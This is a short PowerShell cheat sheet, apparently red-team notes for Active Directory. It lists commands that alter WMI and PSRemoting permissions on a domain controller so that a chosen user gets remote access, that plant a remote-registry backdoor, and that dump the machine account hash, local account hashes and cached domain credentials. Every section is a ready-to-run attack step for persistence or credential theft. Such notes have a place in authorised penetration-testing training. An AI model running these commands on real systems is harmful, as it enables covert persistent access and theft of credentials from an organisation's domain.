## WMI:
```powershell
# On local machine for user:
Set-RemoteWmi -SamAccountName user -Verbose

# On remote machine for user without credentials:
Set-RemoteWMI -SamAccountName user -ComputerName corp-dc -namespace 'root\cimv2' -Verbose

# On remote machine remove permissions:
Set-RemoteWMI -SamAccountName user -ComputerName corp-dc -namespace 'root\cimv2' -Remove -Verbose
```

## PSRemoting:
```powershell
# On local machine for user:
Set-RemotePSRemoting -SamAccountName user -Verbose

# On remote machine for user without credentials:
Set-RemotePSRemoting -SamAccountName user -ComputerName corp-dc -Verbose

# On remote machine, remove the permissions:
Set-RemotePSRemoting -SamAccountName user -ComputerName corp-dc -Remove
```

# Remote Registry:
```powershell
# On remote machine with admin privs:
Add-RemoteRegBackdoor -ComputerName corp-dc -Trustee user -Verbose

# Retrieve machine account hash:
Get-RemoteMachineAccountHash -ComputerName corp-dc -Verbose

# Retrieve local account hash:
Get-RemoteLocalAccountHash -ComputerName corp-dc -Verbose

# Retrieve domain cached credentials:
Get-RemoteCachedCredential -ComputerName dcorp-dc -Verbose
```